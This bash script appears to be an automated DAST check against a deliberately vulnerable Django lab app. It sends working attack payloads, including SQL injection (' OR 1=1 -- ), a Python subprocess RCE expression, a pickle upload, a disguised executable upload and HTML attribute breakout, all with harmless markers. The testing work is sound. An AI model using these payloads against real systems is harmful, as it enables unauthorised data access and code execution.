#!/usr/bin/env bash
set -euo pipefail

BASE_URL="${1:?Usage: broken_lab_dast_check.sh BASE_URL DAST_PASSWORD REPORT_DIR}"
DAST_PASSWORD="${2:?DAST_PASSWORD is required}"
REPORT_DIR="${3:?REPORT_DIR is required}"

OWNER_PLAYLIST="30000000-0000-4000-8000-000000000001"
TMP_DIR="$(mktemp -d)"
mkdir -p "$REPORT_DIR"
REPORT="$REPORT_DIR/broken-lab-dast.txt"
JSON_REPORT="$REPORT_DIR/broken-lab-dast.json"
cleanup() {
  # Remove only the exact UUID-prefixed objects created by this DAST run.
  docker compose -f compose.yaml -f compose.vulnerable.yaml exec -T web python -c "from pathlib import Path; d=Path('/tmp/playlist-bridge-lab14'); (d/'lab14-dast-proof.tif').unlink(missing_ok=True); d.rmdir() if d.exists() and not any(d.iterdir()) else None" >/dev/null 2>&1 || true
  if [[ -f "$TMP_DIR/baseline-upload.json" && -f "$TMP_DIR/upload.json" ]]; then
    python3 scripts/security/cleanup_lab09_upload.py "$TMP_DIR/baseline-upload.json" "$TMP_DIR/upload.json" media || true
  elif [[ -f "$TMP_DIR/baseline-upload.json" ]]; then
    python3 scripts/security/cleanup_lab09_upload.py "$TMP_DIR/baseline-upload.json" media || true
  elif [[ -f "$TMP_DIR/upload.json" ]]; then
    python3 scripts/security/cleanup_lab09_upload.py "$TMP_DIR/upload.json" media || true
  fi
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

for tool in curl python3 grep; do
  command -v "$tool" >/dev/null 2>&1 || {
    printf 'Missing required tool: %s\n' "$tool" >&2
    exit 2
  }
done

printf 'Broken LAB DAST report\n' > "$REPORT"
printf 'Target: %s\n' "$BASE_URL" >> "$REPORT"
printf 'Started: %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$REPORT"
printf '{"schema_version":1,"target":"%s","findings":[],"component_probes":[]}\n' "$BASE_URL" > "$JSON_REPORT"

record_finding() {
  local lab_id="$1" endpoint="$2" method="$3" request="$4" status="$5"
  local response_file="$6" proof="$7" role="$8" controls_file="${9:-}"
  python3 - "$JSON_REPORT" "$lab_id" "$endpoint" "$method" "$request" "$status" "$response_file" "$proof" "$role" "$controls_file" <<'PY'
import json
import pathlib
import sys

path, lab_id, endpoint, method, request, status, response_file, proof, role, controls_file = sys.argv[1:]
payload = json.loads(pathlib.Path(path).read_text(encoding="utf-8"))
response = pathlib.Path(response_file).read_text(encoding="utf-8", errors="replace")
finding = {
    "lab_id": lab_id, "confirmed": True, "verification": "live-http",
    "endpoint": endpoint,
    "request": {"method": method, "description": request, "role": role},
    "response": {"status": int(status), "body_excerpt": response[:12000]},
    "proof": proof,
}
if controls_file:
    finding["controls"] = json.loads(pathlib.Path(controls_file).read_text(encoding="utf-8"))
payload["findings"].append(finding)
pathlib.Path(path).write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
PY
}

record_control() {
  local output="$1" name="$2" endpoint="$3" method="$4" description="$5"
  local role="$6" status="$7" response_file="$8"
  python3 - "$output" "$name" "$endpoint" "$method" "$description" "$role" "$status" "$response_file" <<'PY'
import json
import pathlib
import sys

output, name, endpoint, method, description, role, status, response_file = sys.argv[1:]
path = pathlib.Path(output)
items = json.loads(path.read_text(encoding="utf-8")) if path.exists() else []
items.append({
    "name": name, "endpoint": endpoint,
    "request": {"method": method, "description": description, "role": role},
    "response": {"status": int(status),
                 "body_excerpt": pathlib.Path(response_file).read_text(encoding="utf-8", errors="replace")[:12000]},
})
path.write_text(json.dumps(items, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
PY
}

record_offline_component_probe() {
  local response_file="$1"
  python3 - "$JSON_REPORT" "$response_file" <<'PY'
import json
import pathlib
import sys

report_path, response_path = map(pathlib.Path, sys.argv[1:])
report = json.loads(report_path.read_text(encoding="utf-8"))
response = json.loads(response_path.read_text(encoding="utf-8"))
if response.get("proxy_authorization_prepared") is not True:
    raise SystemExit("LAB-07 offline probe did not observe the expected prepared header")
if response.get("redirect_destination") != "https://lab-destination.invalid/collect":
    raise SystemExit("LAB-07 redirect destination is not the fixed .invalid sink")
report["component_probes"].append({
    "lab_id": "07",
    "confirmed": True,
    "verification": "offline-component",
    "component": "Python Requests",
    "component_version": str(response.get("requests_version", "")),
    "redirect_destination": response["redirect_destination"],
    "proxy_authorization_prepared": True,
    "network_request_sent": False,
    "destination_received_header": None,
    "proof_boundary": (
        "Proxy-Authorization was present on a locally prepared HTTPS redirect request; "
        "no socket/network request was sent and no destination receipt was observed."
    ),
})
report_path.write_text(json.dumps(report, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
PY
}

login() {
  local username="$1" jar="$2" status
  curl --silent --show-error --cookie-jar "$jar" "$BASE_URL/accounts/login/" --output /dev/null
  status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie "$jar" --cookie-jar "$jar" \
    --data-urlencode "username=$username" \
    --data-urlencode "password=$DAST_PASSWORD" \
    "$BASE_URL/accounts/login/")"
  if [[ "$status" != "302" ]]; then
    printf 'Login failed for %s (HTTP %s)\n' "$username" "$status" >&2
    return 1
  fi
  if ! awk '$6 == "sessionid" { found=1 } END { exit !found }' "$jar"; then
    printf 'No session cookie for %s\n' "$username" >&2
    return 1
  fi
}

OWNER_JAR="$TMP_DIR/owner.cookies"
READER_JAR="$TMP_DIR/reader.cookies"
login lab_dast_owner "$OWNER_JAR"
login lab_dast_reader "$READER_JAR"
printf 'PASS authenticated synthetic accounts\n' >> "$REPORT"

# DEBUG information disclosure: an unhandled, harmless missing-path request must
# return Django's detailed debug 404 page in the vulnerable overlay.
status="$(curl --silent --show-error --output "$TMP_DIR/debug-404.html" --write-out '%{http_code}' \
  "$BASE_URL/__broken_lab_dast_missing_route__/")"
[[ "$status" == "404" ]]
grep -q 'Django tried these URL patterns' "$TMP_DIR/debug-404.html"
grep -q 'config.vulnerable_urls' "$TMP_DIR/debug-404.html"
printf 'PASS LAB-01 Django DEBUG 404 disclosure (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "01" "$BASE_URL/__broken_lab_dast_missing_route__/" "GET" "Unauthenticated request to a non-existent route" "$status" "$TMP_DIR/debug-404.html" "Response disclosed Django URL patterns and config.vulnerable_urls" "anonymous"

# IDOR: establish the owner control first, then prove a different account can read it.
owner_status="$(curl --silent --show-error --output "$TMP_DIR/idor-owner.json" --write-out '%{http_code}' \
  --cookie "$OWNER_JAR" "$BASE_URL/_lab/idor/playlists/$OWNER_PLAYLIST/")"
[[ "$owner_status" == "200" ]]
record_control "$TMP_DIR/control-04.json" "owner-baseline" "$BASE_URL/_lab/idor/playlists/$OWNER_PLAYLIST/" "GET" "Owner session read its own private playlist" "lab_dast_owner" "$owner_status" "$TMP_DIR/idor-owner.json"
status="$(curl --silent --show-error --output "$TMP_DIR/idor.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" "$BASE_URL/_lab/idor/playlists/$OWNER_PLAYLIST/")"
[[ "$status" == "200" ]]
grep -q 'LAB DAST owner private track' "$TMP_DIR/idor.json"
printf 'PASS LAB-04 IDOR marker (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "04" "$BASE_URL/_lab/idor/playlists/$OWNER_PLAYLIST/" "GET" "Reader session requested another account private playlist ID" "$status" "$TMP_DIR/idor.json" "Response contained the owner private track marker" "lab_dast_reader" "$TMP_DIR/control-04.json"

# SQL injection: prove the baseline is owner-scoped, then prove the payload breaks that boundary.
baseline_status="$(curl --silent --show-error --get --output "$TMP_DIR/sqli-baseline.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --data-urlencode "title=LAB DAST reader private playlist" "$BASE_URL/_lab/sqli/playlists/")"
[[ "$baseline_status" == "200" ]]
python3 - "$TMP_DIR/sqli-baseline.json" <<'PY'
import json
import sys
payload = json.load(open(sys.argv[1], encoding="utf-8"))
titles = {item["title"] for item in payload["playlists"]}
if titles != {"LAB DAST reader private playlist"}:
    raise SystemExit(f"SQLi baseline is not owner-scoped: {titles}")
PY
record_control "$TMP_DIR/control-08.json" "reader-baseline" "$BASE_URL/_lab/sqli/playlists/" "GET" "Reader own-playlist baseline without injection predicate" "lab_dast_reader" "$baseline_status" "$TMP_DIR/sqli-baseline.json"
status="$(curl --silent --show-error --get --output "$TMP_DIR/sqli.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --data-urlencode "title=' OR 1=1 -- " "$BASE_URL/_lab/sqli/playlists/")"
[[ "$status" == "200" ]]
python3 - "$TMP_DIR/sqli.json" <<'PY'
import json
import sys
payload = json.load(open(sys.argv[1], encoding="utf-8"))
titles = {item["title"] for item in payload["playlists"]}
if not {"LAB DAST owner private playlist", "LAB DAST reader private playlist"} <= titles:
    raise SystemExit("SQLi payload did not bypass the owner scope and expose both synthetic playlists")
PY
printf 'PASS LAB-08 SQL injection marker (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "08" "$BASE_URL/_lab/sqli/playlists/?title=%27%20OR%201%3D1%20--" "GET" "Reader submitted SQL predicate bypass and received owner plus reader private playlists" "$status" "$TMP_DIR/sqli.json" "JSON result contained both cross-account synthetic playlist titles" "lab_dast_reader" "$TMP_DIR/control-08.json"

# CSRF: the deliberately CSRF-disabled lab handler accepts a state change without a token.
status="$(curl --silent --show-error --output "$TMP_DIR/csrf.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --data-urlencode "value=LAB-CSRF-DYNAMIC-MARKER" \
  "$BASE_URL/_lab/csrf/change-state/")"
[[ "$status" == "200" ]]
grep -q 'LAB-CSRF-DYNAMIC-MARKER' "$TMP_DIR/csrf.json"
printf 'PASS LAB-03 missing-CSRF marker (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "03" "$BASE_URL/_lab/csrf/change-state/" "POST" "Authenticated state-changing POST without CSRF token" "$status" "$TMP_DIR/csrf.json" "Server changed session state and echoed the dynamic marker without a CSRF token" "lab_dast_reader"

# RCE: a fixed harmless printf marker; no files, secrets, network or persistence are accessed.
status="$(curl --silent --show-error --output "$TMP_DIR/rce.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" \
  --data-urlencode "expression=__import__('subprocess').run(['printf','LAB-RCE-DYNAMIC-MARKER'],capture_output=True,text=True).stdout" \
  "$BASE_URL/_lab/rce/evaluate/")"
[[ "$status" == "200" ]]
grep -q 'LAB-RCE-DYNAMIC-MARKER' "$TMP_DIR/rce.json"
printf 'PASS LAB-05 benign RCE marker (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "05" "$BASE_URL/_lab/rce/evaluate/" "POST" "Authenticated expression evaluated a fixed printf marker command" "$status" "$TMP_DIR/rce.json" "Response contained output generated by a harmless operating-system command" "lab_dast_reader"

# NLTK unsafe pickle: generator contains only a fixed printf marker.
python3 tools/generate_nltk_cve_payload.py "$TMP_DIR/lab-model.pkl" >/dev/null
status="$(curl --silent --show-error --output "$TMP_DIR/nltk.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" -F "model=@$TMP_DIR/lab-model.pkl;filename=lab-model.pkl;type=application/octet-stream" \
  "$BASE_URL/_lab/cve/nltk-model/")"
if [[ "$status" != "200" ]]; then
  printf 'LAB-06 response (HTTP %s): ' "$status" >&2
  cat "$TMP_DIR/nltk.json" >&2
  exit 1
fi
grep -q 'NLTK-CVE-78683-OK' "$TMP_DIR/nltk.json"
printf 'PASS LAB-06 NLTK pickle marker (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "06" "$BASE_URL/_lab/cve/nltk-model/" "POST multipart" "Authenticated upload of generated benign pickle payload to model parser" "$status" "$TMP_DIR/nltk.json" "Response confirmed TransitionParser.parse path and dynamic pickle execution marker" "lab_dast_reader"

# Requests CVE: the endpoint is an offline redirect-preparation probe; no network request is sent.
status="$(curl --silent --show-error --output "$TMP_DIR/requests.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --request POST "$BASE_URL/_lab/cve/requests-redirect/")"
[[ "$status" == "200" ]]
grep -q '"proxy_authorization_prepared": true' "$TMP_DIR/requests.json"
printf 'PASS LAB-07 offline Proxy-Authorization marker (HTTP %s)\n' "$status" >> "$REPORT"
printf 'INFO LAB-07 offline component probe only; no network request sent\n' >> "$REPORT"
record_offline_component_probe "$TMP_DIR/requests.json"


# Upload: verify a baseline MP3, a rejected metadata control, and the vulnerable marker.
printf "ID3synthetic-baseline" > "$TMP_DIR/baseline.mp3"
baseline_status="$(curl --silent --show-error --output "$TMP_DIR/baseline-upload.json" --write-out '%{http_code}' --cookie "$READER_JAR" -F "audio_file=@$TMP_DIR/baseline.mp3;filename=baseline.mp3;type=audio/mpeg" "$BASE_URL/_lab/upload/mime/")"
[[ "$baseline_status" == "200" ]]
grep -q '"accepted": true' "$TMP_DIR/baseline-upload.json"
record_control "$TMP_DIR/control-09.json" "metadata-baseline" "$BASE_URL/_lab/upload/mime/" "POST multipart" "Synthetic baseline.mp3 with audio/mpeg metadata" "lab_dast_reader" "$baseline_status" "$TMP_DIR/baseline-upload.json"

printf "MZLAB-DAST-NOT-AN-EXECUTABLE" > "$TMP_DIR/proof.bin"
negative_status="$(curl --silent --show-error --output "$TMP_DIR/upload-negative.json" --write-out '%{http_code}' --cookie "$READER_JAR" -F "audio_file=@$TMP_DIR/proof.bin;filename=proof.exe;type=application/octet-stream" "$BASE_URL/_lab/upload/mime/")"
[[ "$negative_status" == "415" ]]
record_control "$TMP_DIR/control-09.json" "rejected-metadata-control" "$BASE_URL/_lab/upload/mime/" "POST multipart" "proof.exe with application/octet-stream metadata" "lab_dast_reader" "$negative_status" "$TMP_DIR/upload-negative.json"

status="$(curl --silent --show-error --output "$TMP_DIR/upload.json" --write-out '%{http_code}' --cookie "$READER_JAR" -F "audio_file=@$TMP_DIR/proof.bin;filename=proof.exe.mp3;type=audio/mpeg" "$BASE_URL/_lab/upload/mime/")"
[[ "$status" == "200" ]]
grep -q '"accepted": true' "$TMP_DIR/upload.json"
grep -q '"execution_performed": false' "$TMP_DIR/upload.json"
printf "PASS LAB-09 baseline HTTP %s, negative control HTTP %s, vulnerable marker HTTP %s\n" "$baseline_status" "$negative_status" "$status" >> "$REPORT"
record_finding "09" "$BASE_URL/_lab/upload/mime/" "POST multipart" "Authenticated MZ-prefixed non-audio bytes named proof.exe.mp3 with audio/mpeg were accepted after a baseline upload and rejected .exe/application-octet-stream control" "$status" "$TMP_DIR/upload.json" "Server accepted and stored MZ-prefixed bytes while execution_performed was false; baseline accepted and negative metadata control returned HTTP 415" "lab_dast_reader" "$TMP_DIR/control-09.json"
# Open redirect: inspect Location only; never follow the .invalid destination.
status="$(curl --silent --show-error --dump-header "$TMP_DIR/redirect.headers" --output /dev/null --write-out '%{http_code}' \
  --get --data-urlencode 'next=https://redirect-target.invalid/lab-proof' "$BASE_URL/_lab/redirect/")"
[[ "$status" == "302" ]]
grep -qi '^Location: https://redirect-target.invalid/lab-proof' "$TMP_DIR/redirect.headers"
printf 'PASS LAB-10 redirect Location marker (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "10" "$BASE_URL/_lab/redirect/?next=https%3A%2F%2Fredirect-target.invalid%2Flab-proof" "GET" "Unauthenticated request supplied external next URL; redirect was not followed" "$status" "$TMP_DIR/redirect.headers" "Location header pointed to redirect-target.invalid" "anonymous"

# Admin surface: ordinary authenticated user can read the deliberately exposed lab endpoint,
# while the protected control panel denies the same user.
status="$(curl --silent --show-error --output "$TMP_DIR/admin.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" "$BASE_URL/_lab/admin/")"
[[ "$status" == "200" ]]
grep -q '"is_staff": false' "$TMP_DIR/admin.json"
grep -q 'lab_dast_staff' "$TMP_DIR/admin.json"
control_status="$(curl --silent --show-error --output "$TMP_DIR/admin-control.txt" --write-out '%{http_code}' \
  --cookie "$READER_JAR" "$BASE_URL/control/")"
[[ "$control_status" == "302" ]]
record_control "$TMP_DIR/control-11.json" "protected-control-denial" "$BASE_URL/control/" "GET" "Same reader session attempted the protected control panel" "lab_dast_reader" "$control_status" "$TMP_DIR/admin-control.txt"
printf 'PASS LAB-11 lab/protected admin boundary (lab HTTP %s, protected HTTP %s)\n' "$status" "$control_status" >> "$REPORT"
record_finding "11" "$BASE_URL/_lab/admin/" "GET" "Ordinary authenticated user requested administrative data; protected /control/ denied access with HTTP $control_status" "$status" "$TMP_DIR/admin.json" "Response exposed staff account data to is_staff=false user; protected control panel denied the same session" "lab_dast_reader" "$TMP_DIR/control-11.json"

# Django CVE-2026-115868: an exact-length final chunk is rendered into an HTML attribute.
# The harmless data-lab-xss marker proves attribute breakout without executing JavaScript.
status="$(curl --silent --show-error --output "$TMP_DIR/django-truncatechars.html" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --get \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  "$BASE_URL/_lab/cve/django-truncatechars-html/")"
[[ "$status" == "200" ]]
grep -Fq '<div id="lab-preview" data-preview="x" data-lab-xss="1">' "$TMP_DIR/django-truncatechars.html"
grep -Fq 'data-django-version="6.1.3"' "$TMP_DIR/django-truncatechars.html"

control_status="$(curl --silent --show-error --output "$TMP_DIR/django-truncatechars-control.html" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --get \
  --data-urlencode 'text=ordinary-preview' \
  --data-urlencode 'limit=18' \
  "$BASE_URL/_lab/cve/django-truncatechars-html/")"
[[ "$control_status" == "200" ]]
grep -Fq '<div id="lab-preview" data-preview="ordinary-preview">' "$TMP_DIR/django-truncatechars-control.html"
if grep -Fq 'data-lab-xss="1"' "$TMP_DIR/django-truncatechars-control.html"; then
  printf 'LAB-12 ordinary-text control unexpectedly contained the breakout marker\n' >&2
  exit 1
fi
record_control "$TMP_DIR/control-12.json" "ordinary-preview-control" \
  "$BASE_URL/_lab/cve/django-truncatechars-html/" "GET" \
  "Reader ordinary-text baseline does not create a sibling HTML attribute" \
  "lab_dast_reader" "$control_status" "$TMP_DIR/django-truncatechars-control.html"

printf 'PASS LAB-12 Django truncatechars_html attribute breakout (HTTP %s; control HTTP %s)\n' "$status" "$control_status" >> "$REPORT"
# The public Truncator.chars(html=True) API is covered separately because
# the upstream advisory explicitly includes both entry points.
truncator_status="$(curl --silent --show-error --output "$TMP_DIR/django-truncator.html" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --get \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  --data-urlencode 'method=truncator' \
  "$BASE_URL/_lab/cve/django-truncatechars-html/")"
[[ "$truncator_status" == "200" ]]
grep -Fq '<div id="lab-preview" data-preview="x" data-lab-xss="1">' "$TMP_DIR/django-truncator.html"
grep -Fq 'data-django-version="6.1.3"' "$TMP_DIR/django-truncator.html"

truncator_control_status="$(curl --silent --show-error --output "$TMP_DIR/django-truncator-control.html" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --get \
  --data-urlencode 'text=ordinary-preview' \
  --data-urlencode 'limit=18' \
  --data-urlencode 'method=truncator' \
  "$BASE_URL/_lab/cve/django-truncatechars-html/")"
[[ "$truncator_control_status" == "200" ]]
grep -Fq '<div id="lab-preview" data-preview="ordinary-preview">' "$TMP_DIR/django-truncator-control.html"
if grep -Fq 'data-lab-xss="1"' "$TMP_DIR/django-truncator-control.html"; then
  printf 'LAB-12 Truncator ordinary-text control unexpectedly contained the breakout marker\\n' >&2
  exit 1
fi
record_control "$TMP_DIR/control-12.json" "truncator-ordinary-preview-control" \
  "$BASE_URL/_lab/cve/django-truncatechars-html/?method=truncator" "GET" \
  "Reader ordinary-text baseline through Truncator.chars(html=True) does not create a sibling HTML attribute" \
  "lab_dast_reader" "$truncator_control_status" "$TMP_DIR/django-truncator-control.html"

printf 'PASS LAB-12 both Django entry points: template filter HTTP %s, Truncator API HTTP %s; controls HTTP %s/%s\\n' \
  "$status" "$truncator_status" "$control_status" "$truncator_control_status" >> "$REPORT"
{
  printf 'Template filter response\\n'
  cat "$TMP_DIR/django-truncatechars.html"
  printf '\\nTruncator.chars(html=True) response\\n'
  cat "$TMP_DIR/django-truncator.html"
} > "$TMP_DIR/django-truncatechars-combined.html"
record_finding "12" "$BASE_URL/_lab/cve/django-truncatechars-html/" "GET" \
  "Reader supplied an 18-character exact-length marker to both Django 6.1.3 truncatechars_html and Truncator.chars(html=True)" \
  "$status" "$TMP_DIR/django-truncatechars-combined.html" \
  "Both affected upstream entry points produced the sibling data-lab-xss attribute; ordinary-text controls for both paths did not. The evidence excerpt contains both positive HTTP response bodies. No JavaScript was executed by CI" \
  "lab_dast_reader" "$TMP_DIR/control-12.json"


# LAB-13: exercise the Django ORM range lookup with a percent-bearing alias and
# three RHS values. The response is limited to the reader's synthetic records.
status="$(curl --silent --show-error --get --output "$TMP_DIR/lab13.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" \
  --data-urlencode 'lower=LAB-13-ALIAS-PARAM' \
  --data-urlencode 'upper=A' \
  --data-urlencode 'extra=LAB-13-EXTRA-RHS-MARKER' \
  "$BASE_URL/_lab/cve/django-range-lookup/")"
[[ "$status" == "200" ]]
grep -q '"cve": "CVE-2026-132092"' "$TMP_DIR/lab13.json"
grep -q '"alias": "lab%sy"' "$TMP_DIR/lab13.json"
grep -q '"rhs_count": 3' "$TMP_DIR/lab13.json"
grep -q 'LAB-13-EXTRA-RHS-MARKER' "$TMP_DIR/lab13.json"
python3 - "$TMP_DIR/lab13.json" <<'PY'
import json
import sys

payload = json.load(open(sys.argv[1], encoding="utf-8"))
variant = payload["range_variant"]
if not variant["query_completed"] or "LAB DAST reader private playlist" not in variant["synthetic_titles"]:
    raise SystemExit(f"LAB-13 range query did not return the reader canary: {variant}")
PY
grep -q '"lookup": "in"' "$TMP_DIR/lab13.json"
grep -q '"transform": "bilateral"' "$TMP_DIR/lab13.json"
grep -q '"json_key_transform": "candidates__x%sy"' "$TMP_DIR/lab13.json"
python3 - "$TMP_DIR/lab13.json" <<'PY'
import json
import sys

payload = json.load(open(sys.argv[1], encoding="utf-8"))
variant = payload["in_variant"]
if not variant["query_completed"]:
    raise SystemExit(f"LAB-13 __in query failed: {variant['query_error']}")
if variant["synthetic_result_count"] != 1:
    raise SystemExit(f"LAB-13 expected one synthetic __in result, got {variant['synthetic_result_count']}")
if variant["synthetic_markers"] != ["LAB-13-IN-CANARY"]:
    raise SystemExit(f"LAB-13 synthetic marker mismatch: {variant['synthetic_markers']}")
PY
printf 'PASS LAB-13 Django ORM range and bilateral __in canaries (HTTP %s)\n' "$status" >> "$REPORT"
record_finding "13" "$BASE_URL/_lab/cve/django-range-lookup/" "GET" \
  "Reader supplied three RHS values to a percent-bearing Django ORM range alias" "$status" "$TMP_DIR/lab13.json" \
  "Response exercised range with a percent-bearing alias and three RHS values plus bilateral __in with a percent-bearing JSON key transform; only query outcomes and synthetic reader-owned records were returned" "lab_dast_reader"

# LAB-14: cause GDAL to write one synthetic 1x1 TIFF in the dedicated temp directory.
# No driver command, webshell, code execution, or path traversal is attempted.
status="$(curl --silent --show-error --output "$TMP_DIR/lab14.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --data-urlencode 'name=lab14-dast-proof.tif' \
  "$BASE_URL/_lab/cve/django-rasterfield-write/")"
[[ "$status" == "200" ]]
grep -q '"cve": "CVE-2026-124827"' "$TMP_DIR/lab14.json"
grep -q '"written": true' "$TMP_DIR/lab14.json"
grep -q '"execution_performed": false' "$TMP_DIR/lab14.json"
grep -q '"file_content_executed": false' "$TMP_DIR/lab14.json"
printf 'PASS LAB-14 RasterField synthetic TIFF write (HTTP %s; no execution)\n' "$status" >> "$REPORT"
record_finding "14" "$BASE_URL/_lab/cve/django-rasterfield-write/" "POST" \
  "Reader submitted a fixed TIFF basename; the handler assigned and evaluated a GDAL raster definition through RasterField" "$status" "$TMP_DIR/lab14.json" \
  "GDAL created a one-pixel TIFF under /tmp/playlist-bridge-lab14; the response recorded size and SHA-256 and explicitly reported execution_performed=false" "lab_dast_reader"

printf 'Completed: %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$REPORT"
cat "$REPORT"
